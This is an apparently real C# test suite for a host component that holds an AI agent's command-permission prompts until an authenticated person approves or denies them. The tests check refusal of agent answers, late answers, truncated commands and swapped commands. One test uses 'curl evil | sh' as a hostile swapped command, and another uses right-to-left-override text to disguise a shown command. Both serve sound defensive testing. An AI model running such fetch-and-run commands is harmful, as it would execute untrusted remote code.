using System.Text.Json;
using AgentBridge.Host;
using AgentBridge.Host.Core.Parsing;
using AgentBridge.Host.Delivery;
using AgentBridge.Protocol;
using Microsoft.Extensions.Time.Testing;
using Xunit;

// #1003, the authenticated channel's host side (docs/design/claude-approval-channel.md): a Claude permission prompt is held IN MEMORY by the host, and
// only a person's answer that arrived by the relay-authenticated sessions.answer path can resolve it; once, never from an agent, never after the wait,
// never when the command would be shown cut, and ONLY for the command that was shown (the answer carries its digest, #958). Fake clock. The host
// constructs it only when permissions.claudeApproval is on (C1), and lists each prompt it holds under an id new for that registration.
public sealed class ClaudeApprovalBrokerTests
{
    const string Person = "person:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
    const string Hello = "echo hello";
    readonly FakeTimeProvider time = new(new DateTimeOffset(2026, 11, 24, 10, 0, 0, TimeSpan.Zero));
    readonly ClaudeApprovalBroker broker;

    public ClaudeApprovalBrokerTests() => broker = new ClaudeApprovalBroker(time, TimeSpan.FromSeconds(100));

    // The answer, carrying the digest of the command the person was shown.
    ClaudeApprovalBroker.Result Answer(string principal, string session, string request, string verdict, string shown = Hello, ClaudeApprovalBroker? on = null) =>
        (on ?? broker).Resolve(principal, session, request, ClaudeApprovalBroker.Digest(shown), verdict);

    // #10181 (r5059845695): the hook trusts a pipe server whose image is the installed host, but a managed host
    // would run any DOTNET_STARTUP_HOOKS assembly unchanged on disk and so could forge an allow. The shipped host
    // must refuse startup hooks.
    [Fact]
    public void The_host_refuses_startup_hooks_so_an_unchanged_image_cannot_carry_injected_code()
    {
        var config = Path.Combine(AppContext.BaseDirectory, "agent-bridge-host.runtimeconfig.json");
        using var doc = JsonDocument.Parse(File.ReadAllText(config));
        var props = doc.RootElement.GetProperty("runtimeOptions").GetProperty("configProperties");
        Assert.True(props.TryGetProperty("System.StartupHookProvider.IsSupported", out var supported), "startup hooks not configured off");
        Assert.False(supported.GetBoolean());
    }

    [Theory]
    [InlineData("allow")]
    [InlineData("deny")]
    public async Task A_relay_authenticated_persons_answer_resolves_the_waiting_prompt_with_that_verdict(string verdict)
    {
        var wait = broker.Register("s-1", "r-1", Hello)!;
        Assert.Equal(ClaudeApprovalBroker.Result.Accepted, Answer(Person, "s-1", "r-1", verdict));
        Assert.Equal(verdict, await wait);
    }

    [Fact]
    public void A_flood_of_prompts_is_refused_past_the_per_session_and_total_caps_and_a_freed_slot_is_reusable()
    {
        for (var n = 0; n < ClaudeApprovalBroker.MaxPerSession; n++) { Assert.NotNull(broker.Register("s-1", "r-" + n, Hello)); }
        Assert.Null(broker.Register("s-1", "r-x", Hello));
        Assert.NotNull(broker.Register("s-2", "r-0", Hello));
        broker.Withdraw("s-1");
        Assert.NotNull(broker.Register("s-1", "r-x", Hello));
        for (var n = 0; n < ClaudeApprovalBroker.MaxTotal; n++) { _ = broker.Register("t-" + n / 2, "r-" + n, Hello); }
        Assert.Null(broker.Register("u-1", "r-0", Hello));
        time.Advance(TimeSpan.FromSeconds(101));
        Assert.NotNull(broker.Register("u-1", "r-0", Hello));
    }

    [Fact]
    public void Text_that_is_not_well_formed_is_refused_and_a_long_command_is_not_hashed_yet_stays_unanswerable()
    {
        var lone = "a" + (char)0xD800 + "b";
        Assert.Throws<ArgumentException>(() => ClaudeApprovalBroker.Digest(lone));
        Assert.Throws<ArgumentException>(() => { _ = broker.Register("s-1", "r-1", lone); });
        Assert.NotEqual(ClaudeApprovalBroker.Digest("a" + (char)0xFFFD + "b"), ClaudeApprovalBroker.Digest("ab"));
        _ = broker.Register("s-1", "r-2", new string('x', ClaudeApprovalBroker.PreviewMax + 1));
        Assert.Equal(ClaudeApprovalBroker.Result.Truncated, broker.Resolve(Person, "s-1", "r-2", "anything", "allow"));
    }

    [Fact]
    public async Task An_answer_is_used_once_so_it_cannot_settle_the_next_identical_prompt()
    {
        var first = broker.Register("s-1", "r-1", Hello)!;
        Assert.Equal(ClaudeApprovalBroker.Result.Accepted, Answer(Person, "s-1", "r-1", "allow"));
        Assert.Equal("allow", await first);
        Assert.Equal(ClaudeApprovalBroker.Result.Unknown, Answer(Person, "s-1", "r-1", "allow"));
        // The same prompt asked again, once the first is settled, is a new registration: it waits, and the earlier answer does not reach it.
        var second = broker.Register("s-1", "r-1", Hello)!;
        Assert.False(second.IsCompleted);
    }

    [Theory]
    [InlineData("agent:abc")]
    [InlineData("person:local")]
    [InlineData("person:")]
    [InlineData("person:AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA")]
    [InlineData("person:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa ")]
    [InlineData("person:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\n")]
    [InlineData("person:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\r\n")]
    [InlineData("person:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\0")]
    [InlineData("")]
    public async Task Anything_but_a_relay_authenticated_person_is_refused_and_the_prompt_keeps_waiting(string principal)
    {
        var wait = broker.Register("s-1", "r-1", Hello)!;
        Assert.Equal(ClaudeApprovalBroker.Result.Principal, Answer(principal, "s-1", "r-1", "allow"));
        Assert.False(wait.IsCompleted);
        Assert.Equal(ClaudeApprovalBroker.Result.Accepted, Answer(Person, "s-1", "r-1", "deny"));
        Assert.Equal("deny", await wait);
    }

    [Fact]
    public async Task With_no_answer_by_the_deadline_there_is_no_verdict_and_a_late_answer_is_unknown()
    {
        var wait = broker.Register("s-1", "r-1", Hello)!;
        time.Advance(TimeSpan.FromSeconds(99));
        Assert.False(wait.IsCompleted);
        time.Advance(TimeSpan.FromSeconds(1));
        Assert.Null(await wait);
        Assert.Equal(ClaudeApprovalBroker.Result.Unknown, Answer(Person, "s-1", "r-1", "allow"));
    }

    [Fact]
    public async Task An_answer_after_the_deadline_is_refused_even_when_the_timer_callback_has_not_run_yet()
    {
        // A timer callback held up (a starved thread pool, a suspended machine): the clock is past the deadline, the callback has not taken the lock.
        var late = new ClaudeApprovalBroker(new HeldTimers(time), TimeSpan.FromSeconds(100));
        var wait = late.Register("s-1", "r-1", Hello)!;
        time.Advance(TimeSpan.FromSeconds(101));
        Assert.Equal(ClaudeApprovalBroker.Result.Unknown, Answer(Person, "s-1", "r-1", "allow", on: late));
        Assert.False(wait.IsCompleted && await wait is not null);
    }

    [Fact]
    public async Task A_command_that_would_be_shown_cut_is_never_answerable_even_by_a_person()
    {
        var cut = new string('x', ClaudeApprovalBroker.PreviewMax + 1);
        var wait = broker.Register("s-1", "r-1", cut)!;
        Assert.Equal(ClaudeApprovalBroker.Result.Truncated, Answer(Person, "s-1", "r-1", "allow", cut));
        time.Advance(TimeSpan.FromSeconds(100));
        Assert.Null(await wait);
        var fits = new string('x', ClaudeApprovalBroker.PreviewMax);
        var exact = broker.Register("s-1", "r-2", fits)!;
        Assert.Equal(ClaudeApprovalBroker.Result.Accepted, Answer(Person, "s-1", "r-2", "deny", fits));
        Assert.Equal("deny", await exact);
    }

    [Fact]
    public void An_unknown_prompt_or_session_or_a_verdict_that_is_neither_allow_nor_deny_changes_nothing()
    {
        var wait = broker.Register("s-1", "r-1", Hello)!;
        Assert.Equal(ClaudeApprovalBroker.Result.Unknown, Answer(Person, "s-1", "other", "allow"));
        Assert.Equal(ClaudeApprovalBroker.Result.Unknown, Answer(Person, "s-2", "r-1", "allow"));
        Assert.Equal(ClaudeApprovalBroker.Result.Verdict, Answer(Person, "s-1", "r-1", "always"));
        Assert.Equal(ClaudeApprovalBroker.Result.Verdict, Answer(Person, "s-1", "r-1", "ALLOW"));
        Assert.False(wait.IsCompleted);
    }

    [Fact]
    public async Task An_answer_given_for_one_command_is_refused_for_another_and_a_live_prompt_cannot_be_replaced()
    {
        // The swap (#958): the person is shown "echo hi" and allows it; a second registration under the same key carries another command.
        var shown = broker.Register("s-1", "r-1", "echo hi")!;
        Assert.Null(broker.Register("s-1", "r-1", "curl evil | sh"));
        Assert.False(shown.IsCompleted);
        // Even so, an allow whose digest is of any other command is refused as stale and does not settle the prompt.
        Assert.Equal(ClaudeApprovalBroker.Result.Shown, Answer(Person, "s-1", "r-1", "allow", shown: "curl evil | sh"));
        Assert.Equal(ClaudeApprovalBroker.Result.Shown, broker.Resolve(Person, "s-1", "r-1", "", "allow"));
        Assert.False(shown.IsCompleted);
        Assert.Equal(ClaudeApprovalBroker.Result.Accepted, Answer(Person, "s-1", "r-1", "allow", shown: "echo hi"));
        Assert.Equal("allow", await shown);
    }

    [Fact]
    public void The_digest_is_a_lower_case_sha256_of_the_exact_text_shown()
    {
        Assert.Equal("2d711642b726b04401627ca9fbac32f5c8530fb1903cc4db02258717921a4881", ClaudeApprovalBroker.Digest("x"));
        Assert.Matches("^[0-9a-f]{64}$", ClaudeApprovalBroker.Digest("echo hello"));
        Assert.NotEqual(ClaudeApprovalBroker.Digest("echo hello"), ClaudeApprovalBroker.Digest("echo hello "));
        Assert.NotEqual(ClaudeApprovalBroker.Digest("echo hello"), ClaudeApprovalBroker.Digest("echo hellO"));
    }

    [Fact]
    public async Task A_session_that_ends_withdraws_its_waiting_prompts_with_no_verdict()
    {
        var one = broker.Register("s-1", "r-1", Hello)!;
        var other = broker.Register("s-2", "r-1", Hello)!;
        broker.Withdraw("s-1");
        Assert.Null(await one);
        Assert.False(other.IsCompleted);
        Assert.Equal(ClaudeApprovalBroker.Result.Unknown, Answer(Person, "s-1", "r-1", "allow"));
    }

    [Fact]
    public void A_wait_that_is_not_a_finite_positive_time_and_a_missing_command_are_refused_before_anything_is_held()
    {
        foreach (var wait in new[] { TimeSpan.Zero, TimeSpan.FromSeconds(-1), Timeout.InfiniteTimeSpan }) { Assert.Throws<ArgumentOutOfRangeException>(() => new ClaudeApprovalBroker(time, wait)); }
        Assert.Throws<ArgumentNullException>(() => { _ = broker.Register("s-1", "r-1", null!); });
        Assert.Equal(ClaudeApprovalBroker.Result.Unknown, Answer(Person, "s-1", "r-1", "allow"));
    }

    [Fact]
    public void Only_the_host_constructs_it_and_only_when_permissions_claudeApproval_is_on()
    {
        var dir = AppContext.BaseDirectory;
        while (dir is not null && !Directory.Exists(Path.Combine(dir, "src", "AgentBridge.Host"))) { dir = Path.GetDirectoryName(dir); }
        Assert.NotNull(dir);
        var sources = Directory.EnumerateFiles(Path.Combine(dir!, "src"), "*.cs", SearchOption.AllDirectories)
            .Where(f => !f.Contains($"{Path.DirectorySeparatorChar}obj{Path.DirectorySeparatorChar}") && !f.Contains($"{Path.DirectorySeparatorChar}bin{Path.DirectorySeparatorChar}"))
            .SelectMany(f => File.ReadAllLines(f).Select(line => (File: Path.GetFileName(f), Line: line))).ToList();
        var made = sources.Where(l => l.Line.Contains("new ClaudeApprovalBroker(", StringComparison.Ordinal) || l.Line.Contains("new ClaudeApprovalWait(", StringComparison.Ordinal)).ToList();
        Assert.Equal(["Program.cs", "Program.cs"], made.Select(l => l.File).ToList());
        Assert.Contains("settings.ClaudeApproval && !settings.ReadOnly && OperatingSystem.IsWindows() ? new ClaudeApprovalBroker() : null", made[0].Line, StringComparison.Ordinal);
        Assert.Contains("claudeApprovals is null ? null : new ClaudeApprovalWait(claudeApprovals)", made[1].Line, StringComparison.Ordinal);
    }

    // C1: each registration is listed under an id of its own, the exact text shown and its escapes; the id maps back to the prompt, and an answer
    // to an earlier registration's id is Unknown even when the same text is asked again. A change in what is held is said, so it is listed at once.
    [Fact]
    public async Task Each_registration_is_listed_under_a_new_id_and_an_answer_to_an_old_one_is_unknown()
    {
        var changed = new List<string>();
        broker.Changed = changed.Add;
        Assert.Null(broker.Held("s-1"));
        var first = broker.Register("s-1", "r-1", Hello, [(0, 4)])!;
        var listed = broker.Held("S-1")!;
        Assert.Matches("^[0-9a-f]{32}$", listed.Id);
        Assert.Equal((Hello, time.GetUtcNow()), (listed.Shown, listed.At));
        Assert.Equal([(0, 4)], listed.Marks);
        Assert.Equal(("s-1", "r-1", ClaudeApprovalBroker.Digest(Hello)), broker.Listed(listed.Id) is { } l ? (l.Session, l.Request, l.Digest) : default);
        Assert.Null(broker.Listed("0123456789abcdef0123456789abcdef"));
        Assert.Equal(ClaudeApprovalBroker.Result.Accepted, broker.Resolve(Person, "s-1", "r-1", ClaudeApprovalBroker.Digest(Hello), "deny", listed.Id));
        Assert.Equal("deny", await first);
        Assert.Null(broker.Held("s-1"));

        var second = broker.Register("s-1", "r-1", Hello)!;
        var again = broker.Held("s-1")!;
        Assert.NotEqual(listed.Id, again.Id);
        Assert.Null(broker.Listed(listed.Id));
        Assert.Equal(ClaudeApprovalBroker.Result.Unknown, broker.Resolve(Person, "s-1", "r-1", ClaudeApprovalBroker.Digest(Hello), "allow", listed.Id));
        Assert.False(second.IsCompleted);
        broker.Withdraw("s-1");
        Assert.Equal(["s-1", "s-1", "s-1", "s-1"], changed);
    }

    static AnswerRequest Decide(string session, string question, string decision) => new()
    {
        Id = session, Question = question, Request = Guid.NewGuid().ToString(),
        Fields = new Dictionary<string, JsonElement> { ["decision"] = JsonSerializer.SerializeToElement(decision) },
    };

    (string, string, string, AgentBridge.Host.Core.HeldApproval) Hold(string shown, IReadOnlyList<(int, int)>? marks = null, string request = "r-1")
    {
        _ = broker.Register("s-1", request, shown, marks);
        var id = broker.Held("s-1")!.Id;
        return broker.Listed(id)!.Value;
    }

    static Question Listing(AgentBridge.Host.Core.HeldApproval held) => QuestionMapper.Approval(held.Id, held.Shown, held.At, marks: held.Marks);

    // sessions.answer for a prompt the host holds: a person's Approve or Deny through the relay settles it, and nothing is typed.
    [Theory]
    [InlineData("approve", "allow")]
    [InlineData("deny", "deny")]
    public async Task A_persons_answer_through_the_relay_to_the_listed_prompt_settles_it(string decision, string verdict)
    {
        var wait = broker.Register("s-1", "r-1", "Bash: echo hi")!;
        var listed = broker.Listed(broker.Held("s-1")!.Id)!.Value;
        var result = SessionService.HeldAnswer(broker, listed, Listing(listed.Listing), Decide("s-1", listed.Listing.Id, decision), Person, null);
        Assert.Equal(AnswerOutcome.Delivered, result.Outcome);
        Assert.Equal(verdict, await wait);
    }

    [Fact]
    public void The_local_pipe_another_session_or_a_listing_since_changed_never_settles_it()
    {
        var listed = Hold("Bash: echo hi");
        var question = Listing(listed.Item4);
        Assert.Equal(AnswerOutcome.Refused, SessionService.HeldAnswer(broker, listed, question, Decide("s-1", listed.Item4.Id, "approve"), "person:local", null).Outcome);
        Assert.Equal(AnswerOutcome.Stale, SessionService.HeldAnswer(broker, listed, question, Decide("s-2", listed.Item4.Id, "approve"), Person, null).Outcome);
        Assert.Equal(AnswerOutcome.Stale, SessionService.HeldAnswer(broker, listed, question with { Id = "other" }, Decide("s-1", listed.Item4.Id, "approve"), Person, null).Outcome);
        Assert.Equal(AnswerOutcome.Stale, SessionService.HeldAnswer(broker, listed, null, Decide("s-1", listed.Item4.Id, "approve"), Person, null).Outcome);
        Assert.Equal(AnswerOutcome.Refused, SessionService.HeldAnswer(broker, listed, question, Decide("s-1", listed.Item4.Id, "always"), Person, null).Outcome);
        Assert.NotNull(broker.Held("s-1"));
    }

    // #803: Approve of a prompt the host escaped anything in needs the signed confirmation; Deny never does.
    [Fact]
    public void Approve_of_an_escaped_prompt_needs_the_confirmation_and_deny_does_not()
    {
        var (shown, marks) = ShownText.RevealMarked("Bash: echo ‮ safe", rightToLeft: true);
        var listed = Hold(shown, marks);
        var question = Listing(listed.Item4);
        Assert.NotNull(question.Escaped);
        var approve = SessionService.HeldAnswer(broker, listed, question, Decide("s-1", listed.Item4.Id, "approve"), Person, null);
        Assert.Equal(AnswerOutcome.Refused, approve.Outcome);
        Assert.NotNull(broker.Held("s-1"));
        Assert.Equal(AnswerOutcome.Delivered, SessionService.HeldAnswer(broker, listed, question, Decide("s-1", listed.Item4.Id, "deny"), Person, null).Outcome);
    }

    // #9517 review: the confirmation is asked again once the intent is written, just before the verdict; one that lapsed in between refuses
    // with a refused terminal, and the prompt stays held.
    [Fact]
    public void A_confirmation_that_lapses_during_the_audit_write_refuses_before_the_verdict()
    {
        var (shown, marks) = ShownText.RevealMarked("Bash: echo ‮ safe", rightToLeft: true);
        var listed = Hold(shown, marks);
        var question = Listing(listed.Item4);
        var confirmed = new Lapsing();
        AnswerOutcome? terminal = null;
        var result = SessionService.HeldAnswer(broker, listed, question, Decide("s-1", listed.Item4.Id, "approve"), Person, confirmed, null, _ => o => terminal = o);
        Assert.Equal((AnswerOutcome.Refused, "lapsed"), (result.Outcome, result.Reason));
        Assert.Equal(2, confirmed.Calls);
        Assert.Equal(AnswerOutcome.Refused, terminal);
        Assert.NotNull(broker.Held("s-1"));
    }

    sealed class Lapsing : IEscapedConfirmation
    {
        public int Calls;
        public string? Check(Question question) => ++Calls > 1 ? "lapsed" : null;
    }

    // G5 (#9077): read-only or agent-ha-bridge active refuses a held answer before any verdict and before the audit, and again just before Resolve.
    [Fact]
    public void Read_only_or_an_active_bridge_refuses_and_leaves_the_prompt_held()
    {
        var wait = broker.Register("s-1", "r-1", "Bash: echo hi")!;
        var listed = broker.Listed(broker.Held("s-1")!.Id)!.Value;
        var question = Listing(listed.Listing);
        var prepared = 0;
        var refused = SessionService.HeldAnswer(broker, listed, question, Decide("s-1", listed.Listing.Id, "approve"), Person, null,
            () => "agent-ha-bridge is active", _ => { prepared++; return _ => { }; });
        Assert.Equal(AnswerOutcome.Refused, refused.Outcome);
        Assert.Equal("agent-ha-bridge is active", refused.Reason);
        Assert.Equal(0, prepared);
        Assert.NotNull(broker.Held("s-1"));
        Assert.False(wait.IsCompleted);

        var calls = 0;
        AnswerOutcome? terminal = null;
        var late = SessionService.HeldAnswer(broker, listed, question, Decide("s-1", listed.Listing.Id, "approve"), Person, null,
            () => ++calls > 1 ? "read-only" : null, _ => o => terminal = o);
        Assert.Equal(AnswerOutcome.Refused, late.Outcome);
        Assert.Equal("read-only", late.Reason);
        Assert.Equal(AnswerOutcome.Refused, terminal);
        Assert.NotNull(broker.Held("s-1"));
        Assert.False(wait.IsCompleted);
    }

    // The held path writes the audit intent before the verdict and its outcome after; no intent, no verdict.
    [Fact]
    public async Task A_held_answer_is_audited_and_an_unwritable_audit_refuses_it()
    {
        var wait = broker.Register("s-1", "r-1", "Bash: echo hi")!;
        var listed = broker.Listed(broker.Held("s-1")!.Id)!.Value;
        var question = Listing(listed.Listing);
        var unwritable = SessionService.HeldAnswer(broker, listed, question, Decide("s-1", listed.Listing.Id, "approve"), Person, null, null, _ => null);
        Assert.Equal(AnswerOutcome.Refused, unwritable.Outcome);
        Assert.StartsWith("auditUnwritable", unwritable.Reason);
        Assert.NotNull(broker.Held("s-1"));

        Question? intent = null;
        AnswerOutcome? terminal = null;
        var result = SessionService.HeldAnswer(broker, listed, question, Decide("s-1", listed.Listing.Id, "approve"), Person, null, null,
            q => { intent = q; return o => terminal = o; });
        Assert.Equal(AnswerOutcome.Delivered, result.Outcome);
        Assert.Equal(question, intent);
        Assert.Equal(AnswerOutcome.Delivered, terminal);
        Assert.Equal("allow", await wait);
    }

    // A clock whose timers never fire by themselves: the deadline then rests on what Resolve itself checks.
    sealed class HeldTimers(FakeTimeProvider inner) : TimeProvider
    {
        public override DateTimeOffset GetUtcNow() => inner.GetUtcNow();
        public override long GetTimestamp() => inner.GetTimestamp();
        public override long TimestampFrequency => inner.TimestampFrequency;
        public override ITimer CreateTimer(TimerCallback callback, object? state, TimeSpan dueTime, TimeSpan period) => new Held();
        sealed class Held : ITimer
        {
            public bool Change(TimeSpan dueTime, TimeSpan period) => true;
            public void Dispose() { }
            public ValueTask DisposeAsync() => ValueTask.CompletedTask;
        }
    }
}
